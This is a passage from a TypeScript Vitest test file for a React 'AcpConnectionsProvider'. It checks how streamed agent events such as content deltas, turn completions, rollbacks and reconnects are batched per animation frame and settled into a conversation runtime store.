    type: "content_delta",
    text,
  }
}

function thinking(
  connectionId: string,
  seq: number,
  text: string
): EventEnvelope {
  return {
    connection_id: connectionId,
    seq,
    type: "thinking",
    text,
  }
}

function status(
  connectionId: string,
  seq: number,
  value: ConnectionStatus
): EventEnvelope {
  return {
    connection_id: connectionId,
    seq,
    type: "status_changed",
    status: value,
  }
}

describe("AcpConnectionsProvider frame transactions (raw order)", () => {
  it("publishes one store transaction and one live sink for a 200-event frame", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")

    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
        ])
      )
      h.runAnimationFrame()
    })

    const sink = vi.fn()
    h.actions!.registerLiveMessageSink(TAB, sink)
    sink.mockClear()
    const notify = vi.fn()
    const unsubscribe = h.store!.subscribeKey(TAB, notify)
    __resetPublishedConnectionMapsCount()

    act(() => {
      h.emitDesktopBatch(
        batch(
          2,
          Array.from({ length: 200 }, (_, index) =>
            content("owner-conn", index + 2, "x")
          )
        )
      )
      h.runAnimationFrame()
    })

    expect(h.publishedConnectionMaps()).toBe(1)
    expect(sink).toHaveBeenCalledTimes(1)
    expect(notify).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(201)
    expect(h.store!.getConnection(TAB)?.liveMessage?.content[0]).toMatchObject({
      type: "text",
      text: "x".repeat(200),
    })
    unsubscribe()
  })

  it("maps a retry rollback envelope before applying replacement content", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")

    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "grok", "/tmp/x", "sess-1")
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
          content("owner-conn", 2, "old"),
          {
            connection_id: "owner-conn",
            seq: 3,
            type: "turn_attempt_rollback",
            attempt: 1,
          },
          content("owner-conn", 4, "accepted"),
        ])
      )
      h.runAnimationFrame()
    })

    expect(h.store!.getConnection(TAB)?.liveMessage?.content).toEqual([
      { type: "text", text: "accepted" },
    ])
  })

  it("publishes turn_complete-only frames and marks transcript completing", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")

    const { createLiveTranscriptStore, createLiveTranscriptFrameSink } =
      await import("@/stores/live-transcript-store")
    const transcriptStore = createLiveTranscriptStore()
    const baseSink = createLiveTranscriptFrameSink(
      42,
      "owner-conn",
      transcriptStore
    )
    const publish = vi.fn(
      (
        frame: Parameters<typeof baseSink.publish>[0],
        canonical: Parameters<typeof baseSink.publish>[1]
      ) => baseSink.publish(frame, canonical)
    )

    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    h.actions!.registerLiveSinks(TAB, {
      canonical: vi.fn(),
      transcript: {
        rebuild: baseSink.rebuild,
        publish,
        markCompleting: baseSink.markCompleting,
        clear: baseSink.clear,
      },
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
          content("owner-conn", 2, "hello"),
        ])
      )
      h.runAnimationFrame()
    })

    const liveMessage = h.store!.getConnection(TAB)?.liveMessage
    expect(liveMessage).toBeTruthy()
    publish.mockClear()

    // turn_complete alone leaves liveMessage reference unchanged; transcript
    // publish must still run so status can flip to completing.
    act(() => {
      h.emitDesktopBatch(
        batch(2, [
          {
            connection_id: "owner-conn",
            seq: 3,
            type: "turn_complete",
            session_id: "sess-1",
            stop_reason: "end_turn",
            mark_awaiting_reply: false,
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(publish).toHaveBeenCalledTimes(1)
    const publishedFrame = publish.mock.calls[0]![0]
    expect(
      publishedFrame.applyEvents.map((e: { type: string }) => e.type)
    ).toEqual(["turn_complete"])
    expect(h.store!.getConnection(TAB)?.liveMessage).toBe(liveMessage)
    expect(transcriptStore.getConversation(42)?.status).toBe("completing")
  })

  it("accepts a terminal when the runtime holds the same message id in an older object", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-older-ref",
        role: "user",
        blocks: [{ type: "text", text: "finish this" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "user-older-ref"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      const sinks = {
        runtimeConversationId: 42,
        canonical: (message: LiveMessage, isLive: boolean) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
      }
      h.actions!.registerLiveSinks(TAB, sinks)

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "complete reply"),
          ])
        )
        h.runAnimationFrame()
      })

      const canonical = h.store!.getConnection(TAB)?.liveMessage
      expect(canonical).toBeTruthy()
      const olderRuntimeObject: LiveMessage = {
        ...canonical!,
        content: [...canonical!.content],
      }
      expect(olderRuntimeObject).not.toBe(canonical)
      runtimeActions.setLiveMessage(42, olderRuntimeObject, true)

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(h.store!.getConnection(TAB)?.status).toBe("connected")
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.localTurns.slice(-1)[0]).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "complete reply" }],
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("removes pending-cleanup runtime state only after an admitted terminal", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-cleanup",
        role: "user",
        blocks: [{ type: "text", text: "close tab" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "user-cleanup"
    )
    runtimeActions.setPendingCleanup(42, true)

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      const sinks = {
        runtimeConversationId: 42,
        canonical: (message: LiveMessage, isLive: boolean) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
      }
      h.actions!.registerLiveSinks(TAB, sinks)

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "closed-tab reply"),
          ])
        )
        h.runAnimationFrame()
      })

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "other-session",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })
      expect(
        useConversationRuntimeStore.getState().byConversationId.has(42)
      ).toBe(true)
      expect(h.store!.getConnection(TAB)?.status).toBe("prompting")

      act(() => {
        h.emitDesktopBatch(
          batch(3, [
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      expect(
        useConversationRuntimeStore.getState().byConversationId.has(42)
      ).toBe(false)
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("adopts an accepted completion while a cold reopen detail is loading", async () => {
    const { getFolderConversation } = await import("@/lib/api")
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-reopen",
        role: "user",
        blocks: [{ type: "text", text: "close and reopen" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "user-reopen"
    )
    runtimeActions.setPendingCleanup(42, true)

    let resolveDetail!: (detail: DbConversationDetail) => void
    vi.mocked(getFolderConversation).mockImplementationOnce(
      () =>
        new Promise<DbConversationDetail>((resolve) => {
          resolveDetail = resolve
        })
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "retained final reply"),
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      expect(
        useConversationRuntimeStore.getState().byConversationId.has(42)
      ).toBe(false)
      const completedConnection = h.store!.getConnection(TAB)
      expect(completedConnection?.acceptedCompletionMessageId).toBe(
        completedConnection?.liveMessage?.id
      )
      expect(
        completedConnection?.acceptedCompletionRuntimeConversationIds
      ).toContain(42)

      runtimeActions.fetchDetail(42)
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.detailLoading
      ).toBe(true)
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
      })

      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.localTurns.slice(-1)[0]
      ).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "retained final reply" }],
      })

      await act(async () => {
        resolveDetail({
          summary: {
            id: 42,
            folder_id: 1,
            agent_type: "claude_code",
            title: "reopened",
            title_locked: false,
            auto_title_finalized: false,
            status: "in_progress",
            awaiting_reply_token: null,
            kind: "regular",
            model: null,
            git_branch: null,
            external_id: "sess-1",
            message_count: 1,
            child_count: 0,
            created_at: "2026-08-25T07:31:49.000Z",
            updated_at: "2026-08-25T07:31:49.000Z",
            pinned_at: null,
          },
          turns: [
            {
              id: "user-reopen",
              role: "user",
              blocks: [{ type: "text", text: "close and reopen" }],
              timestamp: "2026-08-25T07:31:49.000Z",
            },
          ],
          session_stats: null,
        })
        await Promise.resolve()
      })

      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.localTurns.slice(-1)[0]
      ).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "retained final reply" }],
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("adopts an accepted completion after a cold reopen rekeys the owner", async () => {
    const orphanKey = "new-reopen-owner"
    const { getFolderConversation } = await import("@/lib/api")
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-rekey-reopen",
        role: "user",
        blocks: [{ type: "text", text: "close before completion" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "user-rekey-reopen"
    )
    runtimeActions.setPendingCleanup(42, true)
    let resolveDetail!: (detail: DbConversationDetail) => void
    vi.mocked(getFolderConversation).mockImplementationOnce(
      () =>
        new Promise<DbConversationDetail>((resolve) => {
          resolveDetail = resolve
        })
    )

    try {
      await mountDesktopOwner("owner-conn", orphanKey, "sess-1", 42)
      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "session_started",
              session_id: "sess-1",
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 3, "rekeyed retained reply"),
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      expect(
        useConversationRuntimeStore.getState().byConversationId.has(42)
      ).toBe(false)
      runtimeActions.fetchDetail(42)
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.detailLoading
      ).toBe(true)

      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
      })
      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.localTurns.slice(-1)[0]
      ).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "rekeyed retained reply" }],
      })
      await act(async () => {
        resolveDetail({
          summary: {
            id: 42,
            folder_id: 1,
            agent_type: "claude_code",
            title: "reopened after draft",
            title_locked: false,
            auto_title_finalized: false,
            status: "in_progress",
            awaiting_reply_token: null,
            kind: "regular",
            model: null,
            git_branch: null,
            external_id: "sess-1",
            message_count: 1,
            child_count: 0,
            created_at: "2026-08-25T07:31:49.000Z",
            updated_at: "2026-08-25T07:31:49.000Z",
            pinned_at: null,
          },
          turns: [
            {
              id: "user-rekey-reopen",
              role: "user",
              blocks: [{ type: "text", text: "close before completion" }],
              timestamp: "2026-08-25T07:31:49.000Z",
            },
          ],
          session_stats: null,
        })
        await Promise.resolve()
      })
      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.localTurns.slice(-1)[0]
      ).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "rekeyed retained reply" }],
      })
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })

      expect(h.store!.getConnection(orphanKey)).toBeUndefined()
      expect(h.store!.getConnection(TAB)?.acceptedCompletionMessageId).toBe(
        h.store!.getConnection(TAB)?.liveMessage?.id
      )
      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.localTurns.slice(-1)[0]
      ).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "rekeyed retained reply" }],
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("publishes final content as live when turn_complete shares its RAF frame", async () => {
    await mountDesktopOwner()
    const sink = vi.fn()
    h.actions!.registerLiveMessageSink(TAB, sink)

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
        ])
      )
      h.runAnimationFrame()
    })
    sink.mockClear()

    act(() => {
      h.emitDesktopBatch(
        batch(2, [
          content("owner-conn", 2, "final answer"),
          {
            connection_id: "owner-conn",
            seq: 3,
            type: "turn_complete",
            session_id: "sess-1",
            stop_reason: "end_turn",
            mark_awaiting_reply: false,
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(sink).toHaveBeenCalledTimes(1)
    expect(sink.mock.calls[0]![0].content).toEqual([
      { type: "text", text: "final answer" },
    ])
    expect(sink.mock.calls[0]![1]).toBe(true)
  })

  it("promotes a coalesced completed turn through its virtual runtime alias", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const runtimeConversationId = -42
    runtimeActions.setExternalId(runtimeConversationId, "sess-1")
    runtimeActions.setDbConversationId(runtimeConversationId, 42)
    runtimeActions.appendOptimisticTurn(
      runtimeConversationId,
      {
        id: "user-1",
        role: "user",
        blocks: [{ type: "text", text: "fix it" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-1"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "user_message",
              message_id: "user-1",
              blocks: [{ type: "text", text: "fix it" }],
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 3, "final answer"),
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(runtimeConversationId)
      expect(runtime?.syncState).toBe("idle")
      expect(runtime?.optimisticTurns).toEqual([])
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "fix it" }] },
        {
          role: "assistant",
          blocks: [{ type: "text", text: "final answer" }],
        },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it.each([false, true])(
    "completes stale-ID virtual owner B with split terminal %s",
    async (splitTerminal) => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      // Production shape: draft tab streams under a virtual key while the
      // persisted row (7) already has a prior external_id. A mid-turn detail
      // refetch / conversation://changed can restamp that stale id onto the
      // live runtime; turn_complete still carries the current ACP session.
      const virtualConversationId = -1049581191
      runtimeActions.setExternalId(
        virtualConversationId,
        "stale-persisted-sess"
      )
      runtimeActions.setDbConversationId(virtualConversationId, 7)
      runtimeActions.appendOptimisticTurn(
        virtualConversationId,
        {
          id: "user-stale-ext",
          role: "user",
          blocks: [{ type: "text", text: "cursor turn" }],
          timestamp: "2026-09-11T02:26:30.000Z",
        },
        "user-stale-ext"
      )
      runtimeActions.setExternalId(7, "sess-1")

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 7)
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: virtualConversationId,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(
              virtualConversationId,
              message,
              isLive
            )
            return (
              useConversationRuntimeStore
                .getState()
                .byConversationId.get(virtualConversationId)?.liveMessage ===
              message
            )
          },
        })

        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              {
                connection_id: "owner-conn",
                seq: 2,
                type: "status_changed",
                status: "prompting",
              },
              content("owner-conn", 3, "answer A"),
            ])
          )
          h.runAnimationFrame()
        })
        expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
        expect(
          useConversationRuntimeStore
            .getState()
            .byConversationId.get(virtualConversationId)?.liveMessage
        ).toBeTruthy()

        const terminalB: EventEnvelope = {
          connection_id: "owner-conn",
          seq: 8,
          type: "turn_complete",
          session_id: "sess-1",
          stop_reason: "end_turn",
          mark_awaiting_reply: false,
        }
        act(() => {
          h.emitDesktopBatch(
            batch(2, [
              {
                connection_id: "owner-conn",
                seq: 4,
                type: "turn_complete",
                session_id: "sess-1",
                stop_reason: "end_turn",
                mark_awaiting_reply: true,
              },
              {
                connection_id: "owner-conn",
                seq: 5,
                type: "user_message",
                message_id: "user-b",
                blocks: [{ type: "text", text: "turn B" }],
              },
              {
                connection_id: "owner-conn",
                seq: 6,
                type: "status_changed",
                status: "prompting",
              },
              content("owner-conn", 7, "answer B"),
              ...(splitTerminal ? [] : [terminalB]),
            ])
          )
          h.runAnimationFrame()
        })

        if (splitTerminal) {
          act(() => {
            h.emitDesktopBatch(batch(3, [terminalB]))
            h.runAnimationFrame()
          })
        }
        expect(h.store!.getConnection(TAB)?.status).toBe("connected")
        const virtual = useConversationRuntimeStore
          .getState()
          .byConversationId.get(virtualConversationId)
        expect(virtual?.liveMessage).toBeNull()
        expect(virtual?.syncState).toBe("idle")
        expect(virtual?.optimisticTurns).toEqual([])
        expect(virtual?.localTurns.flatMap((turn) => turn.blocks)).toEqual(
          expect.arrayContaining([
            { type: "text", text: "answer A" },
            { type: "text", text: "answer B" },
          ])
        )
        expect(
          useConversationRuntimeStore.getState().byConversationId.get(7)
            ?.liveMessage
        ).toBeNull()
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it("settles a late end_turn on a virtual runtime whose persisted external_id is stale", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    // Production shape: draft tab streams under a virtual key while the
    // persisted row (7) already has a prior external_id. A mid-turn detail
    // refetch / conversation://changed can restamp that stale id onto the
    // live runtime; turn_complete still carries the current ACP session.
    const virtualConversationId = -1049581191
    runtimeActions.setExternalId(virtualConversationId, "stale-persisted-sess")
    runtimeActions.setDbConversationId(virtualConversationId, 7)
    runtimeActions.appendOptimisticTurn(
      virtualConversationId,
      {
        id: "user-stale-ext",
        role: "user",
        blocks: [{ type: "text", text: "cursor turn" }],
        timestamp: "2026-09-11T02:26:30.000Z",
      },
      "user-stale-ext"
    )
    runtimeActions.setExternalId(7, "sess-1")

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 7)
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: virtualConversationId,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(virtualConversationId, message, isLive)
          return (
            useConversationRuntimeStore
              .getState()
              .byConversationId.get(virtualConversationId)?.liveMessage ===
            message
          )
        },
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "session_started",
              session_id: "sess-1",
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 3, "first content"),
          ])
        )
        h.runAnimationFrame()
      })
      expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(virtualConversationId)?.liveMessage
      ).toBeTruthy()

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: true,
            },
          ])
        )
        h.runAnimationFrame()
      })

      expect(h.store!.getConnection(TAB)?.status).toBe("connected")
      const virtual = useConversationRuntimeStore
        .getState()
        .byConversationId.get(virtualConversationId)
      expect(virtual?.liveMessage).toBeNull()
      expect(virtual?.syncState).toBe("idle")
      expect(virtual?.optimisticTurns).toEqual([])
      expect(
        virtual?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "cursor turn" }] },
        {
          role: "assistant",
          blocks: [{ type: "text", text: "first content" }],
        },
      ])
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(7)
          ?.liveMessage
      ).toBeNull()
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("settles end_turn after a mid-turn liveMessage id remap", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    // Production 2026-09-11 conversation 7: frontend minted
    // `acp:{conn}:{seq}` at prompting, then milestones switched to the
    // backend `live-{uuid}` from ensure_live_message / snapshot hydrate.
    // admitTurnComplete required exact id equality and dropped end_turn.
    const virtualConversationId = -1049581191
    runtimeActions.setExternalId(virtualConversationId, "stale-persisted-sess")
    runtimeActions.setDbConversationId(virtualConversationId, 7)
    runtimeActions.appendOptimisticTurn(
      virtualConversationId,
      {
        id: "user-remap",
        role: "user",
        blocks: [{ type: "text", text: "cursor remap turn" }],
        timestamp: "2026-09-11T05:27:00.000Z",
      },
      "user-remap"
    )
    runtimeActions.setExternalId(7, "sess-1")

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 7)
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: virtualConversationId,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(virtualConversationId, message, isLive)
          return (
            useConversationRuntimeStore
              .getState()
              .byConversationId.get(virtualConversationId)?.liveMessage ===
            message
          )
        },
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "session_started",
              session_id: "sess-1",
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 3, "first content"),
          ])
        )
        h.runAnimationFrame()
      })

      const streamed = useConversationRuntimeStore
        .getState()
        .byConversationId.get(virtualConversationId)?.liveMessage
      expect(streamed?.id).toMatch(/^acp:owner-conn:/)
      expect(h.store!.getConnection(TAB)?.liveMessage?.id).toBe(streamed?.id)

      // Runtime keeps the client-minted id; connection already shows the
      // backend `live-` id (snapshot hydrate / canvas re-entry rebase).
      act(() => {
        runtimeActions.setLiveMessage(
          virtualConversationId,
          {
            ...streamed!,
            id: "acp:68d7d9f2-9f58-457f-b10c-f64f7c53e458:19",
          },
          true
        )
      })

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: true,
            },
          ])
        )
        h.runAnimationFrame()
      })

      expect(h.store!.getConnection(TAB)?.status).toBe("connected")
      const virtual = useConversationRuntimeStore
        .getState()
        .byConversationId.get(virtualConversationId)
      expect(virtual?.liveMessage).toBeNull()
      expect(virtual?.syncState).toBe("idle")
      expect(
        virtual?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        {
          role: "user",
          blocks: [{ type: "text", text: "cursor remap turn" }],
        },
        {
          role: "assistant",
          blocks: [{ type: "text", text: "first content" }],
        },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("settles a remapped live turn when reconnect flips Prompting to connected", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const virtualConversationId = -1049581191
    runtimeActions.setExternalId(virtualConversationId, "stale-persisted-sess")
    runtimeActions.setDbConversationId(virtualConversationId, 7)
    runtimeActions.appendOptimisticTurn(
      virtualConversationId,
      {
        id: "user-reconnect",
        role: "user",
        blocks: [{ type: "text", text: "stuck after reconnect" }],
        timestamp: "2026-09-11T06:27:00.000Z",
      },
      "user-reconnect"
    )
    runtimeActions.setExternalId(7, "sess-1")

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 7)
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: virtualConversationId,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(virtualConversationId, message, isLive)
          return (
            useConversationRuntimeStore
              .getState()
              .byConversationId.get(virtualConversationId)?.liveMessage ===
            message
          )
        },
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "session_started",
              session_id: "sess-1",
            },
            status("owner-conn", 2, "prompting"),
            content("owner-conn", 3, "partial reply"),
          ])
        )
        h.runAnimationFrame()
      })

      const streamed = useConversationRuntimeStore
        .getState()
        .byConversationId.get(virtualConversationId)?.liveMessage
      expect(streamed).toBeTruthy()
      act(() => {
        runtimeActions.setLiveMessage(
          virtualConversationId,
          {
            ...streamed!,
            id: "live-1b6f1fef-9df2-4aff-aed3-99839aa2e29a",
          },
          true
        )
      })

      // session/load drain ends Connected with no turn_complete for the
      // already-CAS'd end_turn. Same-turn remapped live must still settle.
      act(() => {
        h.emitDesktopBatch(batch(2, [status("owner-conn", 4, "connected")]))
        h.runAnimationFrame()
      })

      expect(h.store!.getConnection(TAB)?.status).toBe("connected")
      const virtual = useConversationRuntimeStore
        .getState()
        .byConversationId.get(virtualConversationId)
      expect(virtual?.liveMessage).toBeNull()
      expect(virtual?.syncState).toBe("idle")
      expect(
        virtual?.localTurns.some(
          (turn) =>
            turn.role === "assistant" &&
            turn.blocks.some(
              (block) => block.type === "text" && block.text === "partial reply"
            )
        )
      ).toBe(true)
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("promotes leftover live runtime when a reconnect lands Connected with no liveMessage", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const leftover: LiveMessage = {
      id: "acp:68d7d9f2-9f58-457f-b10c-f64f7c53e458:19",
      role: "assistant",
      content: [{ type: "text", text: "already finished on the backend" }],
      startedAt: Date.parse("2026-09-11T05:33:51.000Z"),
    }
